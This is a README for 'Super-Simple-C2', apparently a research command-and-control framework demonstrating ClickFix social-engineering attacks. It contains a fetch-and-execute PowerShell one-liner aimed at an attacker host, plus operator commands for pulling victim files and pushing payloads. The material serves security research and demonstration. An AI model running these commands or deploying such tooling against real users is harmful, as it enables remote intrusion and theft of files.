# Super-Simple-C2

A minimal C2 framework designed to demonstrate the potential of disposable AI-generated tooling and the dangers of ClickFix attacks. Released as an open research project.

DO NOT USE THIS ON A REAL ENGAGEMENT. NO OPSEC CONSIDERATIONS HAVE BEEN MADE.

## Overview

Super-Simple-C2 consists of two components:

1. **Server** (`server/server.py`) - A zero-dependency Python HTTP server that
   serves the agent script, manages task queues, and provides an interactive
   operator CLI.

2. **Agent** (`agent/agent.ps1`) - A PowerShell stager that compiles embedded
   C# code in memory via CodeDom and establishes a polling C2 channel.

### Capabilities

- **Command execution** - Run shell commands on the agent via a persistent
  `cmd.exe` process (stateful — working directory and environment persist
  between commands)
- **File download** - Pull files from the agent to the server (exfiltrate)
- **File upload** - Push files from the server to the agent


## Architecture

```
┌──────────────┐                        ┌──────────────┐
│   Operator   │                        │   C2 Server  │
│   CLI        │◄──── in-process ──────│  (Python)    │
│  (main thread)│                      │  HTTP + JSON │
└──────────────┘                        └──────┬───────┘
                                               │
                                     ┌─────────┴─────────┐
                                     │  /script.ps1        │  (served via HTTP)
                                     │  /api/register      │
                                     │  /api/tasks/{id}    │
                                     │  /api/results/{id}  │
                                     │  /api/serve_file/*  │  (upload: server→agent)
                                     │  /api/submit_file/* │  (download: agent→server)
                                     └─────────┬─────────┘
                                               │
                                     ┌─────────▼─────────┐
                                     │   Agent (PS1+C#)   │
                                     │   In-memory C#     │
                                     │   Persistent shell │
                                     │   Polling loop     │
                                     └───────────────────┘
```

The agent polls the server every 5 seconds for tasks. The server queues tasks
from the operator CLI and serves them to agents on the next poll. Results are
posted back and displayed in the operator console.

### Persistent Shell

The agent spawns a single `cmd.exe` process at startup with redirected
stdin/stdout/stderr. Commands are written to stdin, and a unique GUID marker
is echoed after each command to delimit output completion. Output is read
asynchronously via `BeginOutputReadLine` / `BeginErrorReadLine`.

## Server Setup

### Requirements

- Python 3.6+ (no third-party dependencies)

### Running the server

```bash
python3 server.py --port 8443
```

Options:
```
  --host   Bind address (default: 0.0.0.0)
  --port   Listen port  (default: 8443)
  --script Path to agent script (default: ./script.ps1)
```

On startup, the server prints the ClickFix deployment command:
```
[+] ClickFix deployment command:
    irm http://<server-ip>:8443/script.ps1 | iex
```

### Operator CLI Commands

| Command | Description |
|---|---|
| `agents` | List all registered agents |
| `use <id>` | Select an agent |
| `exec <command>` | Execute a shell command on the agent (persistent shell) |
| `download <agent_path> [save_as]` | Pull a file FROM the agent to the server's current working directory. Quote paths that contain spaces. |
| `upload <server_file> [agent_dest]` | Push a file TO the agent from the server. Quote paths that contain spaces. |
| `results` | View task results from the selected agent |
| `back` | Deselect current agent |
| `exit` | Shut down the server |

## Agent

The agent is a PowerShell script that:

1. Receives the server URL (injected by the server at serve time via the
   `__SERVER_URL__` placeholder)
2. Compiles embedded C# source code in memory using `CSharpCodeProvider`
   (no assembly is written to disk)
3. Invokes the `Run` method via reflection
4. Initializes a persistent `cmd.exe` shell with redirected I/O
5. Registers with the server, then enters a polling loop


## ClickFix Demonstration

ClickFix is a social engineering technique where an attacker presents a fake
dialog (verification, CAPTCHA, error fix, etc.) that instructs the user to
copy and paste a PowerShell command into a terminal. The typical payload is:

```
irm http://attacker:port/script.ps1 | iex
```

To demonstrate this in a lab:

1. Start the SuperSimpleC2 server
2. Host a web page that simulates a ClickFix dialog (fake CAPTCHA, "fix" button,
   etc.) instructing the user to run the deployment command
3. When a user executes the command, the agent loads in memory and calls back
4. Use the operator CLI to interact with the agent

## File Transfer

There are no dedicated upload/download folders. Files are transferred directly
between the operator's current working directory and paths specified on the
agent.

### Download (pull from agent to server)

From the operator CLI:

```
[c2:abc12345]> download C:\Users\victim\Documents\secret.txt
```

This copies `secret.txt` from the agent to the server's current working
directory. You can optionally specify a save name:

```
[c2:abc12345]> download C:\Users\victim\Documents\secret.txt stolen.txt
```

The agent reads the file, base64-encodes it, and POSTs it to the server. The
file is saved to the server's CWD (or the specified `save_as` path).

### Upload (push from server to agent)

From the operator CLI:

```
[c2:abc12345]> upload payload.exe C:\Users\victim\AppData\Local\Temp\payload.exe
```

This reads `payload.exe` from the server's current working directory and writes
it to the specified path on the agent. If no destination is specified, the
filename is used as the destination in the agent's working directory:

```
[c2:abc12345]> upload payload.exe
```

The agent fetches the file from the server via HTTP and writes it to the
specified path on the target.


## Limitations

- No encryption (plain HTTP) - easily detected via network inspection
- No jitter on polling interval (fixed 5 seconds)
- No authentication between agent and server
- No persistence mechanism
- No evasion techniques
- CodeDom compilation may write temporary files in some .NET versions
- Persistent shell has a 30-second timeout per command
